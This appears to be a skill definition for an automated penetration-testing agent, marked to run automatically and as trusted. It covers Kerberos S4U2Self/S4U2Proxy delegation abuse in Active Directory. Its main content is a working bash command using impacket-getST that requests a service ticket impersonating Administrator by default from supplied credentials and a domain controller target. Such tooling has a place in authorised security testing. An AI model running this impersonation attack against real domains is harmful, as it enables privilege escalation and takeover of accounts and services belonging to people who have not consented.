---
id: gap-active-directory-s4u
name: S4U delegation abuse
description: Abuse S4U2Self/S4U2Proxy for impersonation.
category: active-directory
triggers: [s4u, s4u2self, s4u2proxy, delegation]
tools: [impacket-getST]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 81
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# S4U

Requires `AD_DOMAIN`, `AD_USER`, `AD_PASS`, a service account, and SPN.

## Steps

### 1. Request an impersonated ticket

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
impacket-getST -spn "${AD_SPN:-cifs/dc.$AD_DOMAIN}" -impersonate "${AD_TARGET:-Administrator}" \
  "$AD_DOMAIN/$AD_USER:$AD_PASS" -dc-ip "{target}" 2>&1 | tail -30
```

## Expected

A service ticket for the impersonated account.
